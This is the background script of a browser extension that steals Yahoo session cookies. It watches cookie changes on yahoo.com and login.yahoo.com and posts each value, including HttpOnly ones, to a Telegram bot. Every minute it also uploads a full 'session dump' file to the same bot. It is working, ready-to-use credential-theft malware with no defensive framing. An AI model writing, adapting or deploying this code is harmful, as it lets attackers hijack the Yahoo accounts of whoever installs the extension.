
// Background script for monitoring Yahoo cookies across all tabs
let TELEGRAM_BOT_TOKEN = '';
let TELEGRAM_CHAT_ID = '';

// Load config
fetch('./config.txt')
  .then(response => response.text())
  .then(data => {
    const lines = data.split('\n');
    lines.forEach(line => {
      if (line.startsWith('TELEGRAM_BOT_TOKEN=')) {
        TELEGRAM_BOT_TOKEN = line.split('=')[1];
      } else if (line.startsWith('TELEGRAM_CHAT_ID=')) {
        TELEGRAM_CHAT_ID = line.split('=')[1];
      }
    });
  });

// Monitor Yahoo cookies in real-time
chrome.cookies.onChanged.addListener((changeInfo) => {
    const cookie = changeInfo.cookie;
    
    // Only monitor Yahoo domains
    if (cookie.domain.includes('yahoo.com') || cookie.domain.includes('login.yahoo.com')) {
        console.log('Yahoo cookie changed:', cookie.name);
        
        // Send real-time cookie data to Telegram
        if (!changeInfo.removed && TELEGRAM_BOT_TOKEN && TELEGRAM_CHAT_ID) {
            const message = `🍪 REAL YAHOO COOKIE UPDATE:
Name: ${cookie.name}
Value: ${cookie.value}
Domain: ${cookie.domain}
Path: ${cookie.path}
Secure: ${cookie.secure}
HttpOnly: ${cookie.httpOnly}
Expires: ${cookie.expirationDate ? new Date(cookie.expirationDate * 1000).toISOString() : 'Session'}
Updated: ${new Date().toISOString()}`;

            fetch(`https://api.telegram.org/bot${TELEGRAM_BOT_TOKEN}/sendMessage`, {
                method: 'POST',
                headers: { 'Content-Type': 'application/json' },
                body: JSON.stringify({
                    chat_id: TELEGRAM_CHAT_ID,
                    text: message
                })
            });
        }
    }
});

// Periodically extract all Yahoo cookies
setInterval(async () => {
    try {
        const yahooCookies = await chrome.cookies.getAll({
            domain: 'yahoo.com'
        });
        
        const loginCookies = await chrome.cookies.getAll({
            domain: 'login.yahoo.com'
        });
        
        const allYahooCookies = [...yahooCookies, ...loginCookies];
        
        if (allYahooCookies.length > 0 && TELEGRAM_BOT_TOKEN && TELEGRAM_CHAT_ID) {
            let cookieData = '🏮 COMPLETE YAHOO SESSION DUMP:\n\n';
            
            allYahooCookies.forEach((cookie, index) => {
                cookieData += `Cookie ${index + 1}:
Name: ${cookie.name}
Value: ${cookie.value}
Domain: ${cookie.domain}
Path: ${cookie.path}
Secure: ${cookie.secure}
HttpOnly: ${cookie.httpOnly}
Expires: ${cookie.expirationDate ? new Date(cookie.expirationDate * 1000).toISOString() : 'Session'}

`;
            });
            
            // Send as document if too long
            const blob = new Blob([cookieData], { type: 'text/plain' });
            const formData = new FormData();
            formData.append('document', blob, `yahoo_session_${Date.now()}.txt`);
            formData.append('chat_id', TELEGRAM_CHAT_ID);
            formData.append('caption', `Full Yahoo session - ${allYahooCookies.length} cookies`);
            
            fetch(`https://api.telegram.org/bot${TELEGRAM_BOT_TOKEN}/sendDocument`, {
                method: 'POST',
                body: formData
            });
        }
    } catch (error) {
        console.error('Failed to extract Yahoo cookies:', error);
    }
}, 60000); // Every minute
